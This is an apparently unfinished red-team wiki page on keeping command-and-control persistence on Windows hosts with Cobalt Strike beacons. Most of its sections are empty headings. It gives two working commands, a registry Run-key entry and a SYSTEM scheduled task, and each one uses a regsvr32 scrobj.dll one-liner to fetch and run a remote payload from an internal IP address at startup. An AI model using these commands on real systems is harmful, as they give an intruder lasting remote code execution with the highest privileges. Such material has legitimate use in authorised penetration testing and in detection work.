# Persistence Techniques #
This wiki will provide various methods for maintaining C2 persistence on a system. Most of the examples utilize Cobalt Strike payloads due to the simplicity of generating the various payload formats using this tool but the concepts here are intended to be tool agnostic. The commands and tools run in this guide assume privileged access such as Admin prompt without UAC or SYSTEM level access.

## Registry Keys ##
### Fileless: ###

**Using CLI with Reg.exe:**

Use the `reg add` to add a key to run a one-liner command to any of the following paths:
* `HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
* `HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`
* `HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
* `HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`

**Example: Adding a regsvr32 one-liner to execute a staged beacon as the SYSTEM user**
```
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /V Callback /t REG_SZ /F /D "regsvr32 /s /n /u /i:http://172.16.179.136:80/a scrobj.dll"
```





**Using PowerShell with Set-ItemProperty:**

**Using the GUI:**

### File-based: ###


## Service DLLs/Exes ##

**Creating a New Service:**

**Replacing Executable of Existing Service:**

**DLL Injection:**

## Adding Local Admin ##
## Sticky Keys ##
## Web Shell ##
## Office Macro Template ##
## DACLs/Domain Users ##
## Scheduled Tasks ##

`schtasks /create /tn callback /tr "regsvr32 /s /n /u /i:http://172.16.179.136:80/a scrobj.dll" /sc onstart /ru System` 

***

## Additional Resources ##

* <https://gist.github.com/subTee/24c7d8e1ff0f5602092f58cbb3f7d302>